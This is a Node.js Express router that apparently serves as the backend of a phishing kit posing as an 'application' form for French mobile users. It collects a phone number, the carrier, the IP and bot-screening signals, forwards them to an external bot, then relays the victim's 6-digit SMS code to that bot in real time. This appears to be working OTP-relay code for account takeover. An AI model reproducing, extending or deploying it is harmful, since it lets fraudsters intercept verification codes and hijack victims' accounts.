const express = require('express');
const crypto = require('crypto');

const router = express.Router();
const BOT = process.env.BOT_URL;
const TOKEN = process.env.BOT_TOKEN;
const H = { Authorization: `Bearer ${TOKEN}`, 'content-type': 'application/json' };
const items = new Map();

function item(id) {
  if (!items.has(id)) {
    items.set(id, {
      id,
      bot: { codeRequested: false, digits: 6, resend: false, blacklisted: false, done: false },
    });
  }
  return items.get(id);
}

router.post('/postulation', (req, res) => {
  const { country, username, identifier, testOption, ip, deviceId, deviceSignals, isVpnDetected, powChallenge, powNonce, dwellTime, hasHumanInput } = req.body;

  if (!/^\d{10}$/.test(identifier || '')) return res.json({ success: false, message: 'Numero invalide.' });
  if (country === 'France' && !/^0[67]/.test(identifier)) return res.json({ success: false, message: 'Le numero doit commencer par 06 ou 07.' });
  if (!testOption) return res.json({ success: false, message: 'Selectionne un operateur.' });

  const id = crypto.randomUUID();
  Object.assign(item(id), { country, username, identifier, testOption, ip, deviceId, deviceSignals, isVpnDetected, powChallenge, powNonce, dwellTime, hasHumanInput });

  res.json({ success: true, postulationId: id });

  fetch(`${BOT}/webhook/postulation`, {
    method: 'POST',
    headers: H,
    body: JSON.stringify({ postulationId: id, identifier, testOption, country, ip }),
  }).catch(() => {});
});

router.get('/status/:id', (req, res) => {
  const it = items.get(req.params.id);
  if (!it) return res.json({ blacklisted: true });
  res.json({
    akayraRequested: it.bot.codeRequested,
    digits: it.bot.digits,
    isResend: it.bot.resend,
    blacklisted: it.bot.blacklisted,
    done: it.bot.done,
  });
});

router.post('/code', async (req, res) => {
  const { postulationId, code } = req.body;
  if (!items.has(postulationId)) return res.json({ success: false, message: 'Session expiree.' });
  if (!/^\d{6}$/.test(code || '')) return res.json({ success: false, message: 'Le code doit comporter 6 chiffres.' });

  try {
    const r = await fetch(`${BOT}/webhook/code`, {
      method: 'POST',
      headers: H,
      body: JSON.stringify({ postulationId, code }),
      signal: AbortSignal.timeout(25000),
    });
    res.json(await r.json());
  } catch (e) {
    res.json({ success: false, message: 'Delai depasse, reessaie.' });
  }
});

router.use('/bot', (req, res, next) => {
  if (req.headers.authorization !== `Bearer ${TOKEN}`) return res.status(401).end();
  next();
});

router.post('/bot/code-requested', (req, res) => {
  const it = items.get(req.body.postulationId);
  if (it) it.bot = { ...it.bot, codeRequested: true, digits: req.body.digits || 6, resend: !!req.body.resend };
  res.status(204).end();
});

router.post('/bot/result', (req, res) => {
  const it = items.get(req.body.postulationId);
  if (it && req.body.success) it.bot.done = true;
  res.status(204).end();
});

router.post('/bot/blacklisted', (req, res) => {
  const it = items.get(req.body.postulationId);
  if (it) it.bot.blacklisted = true;
  res.status(204).end();
});

module.exports = router;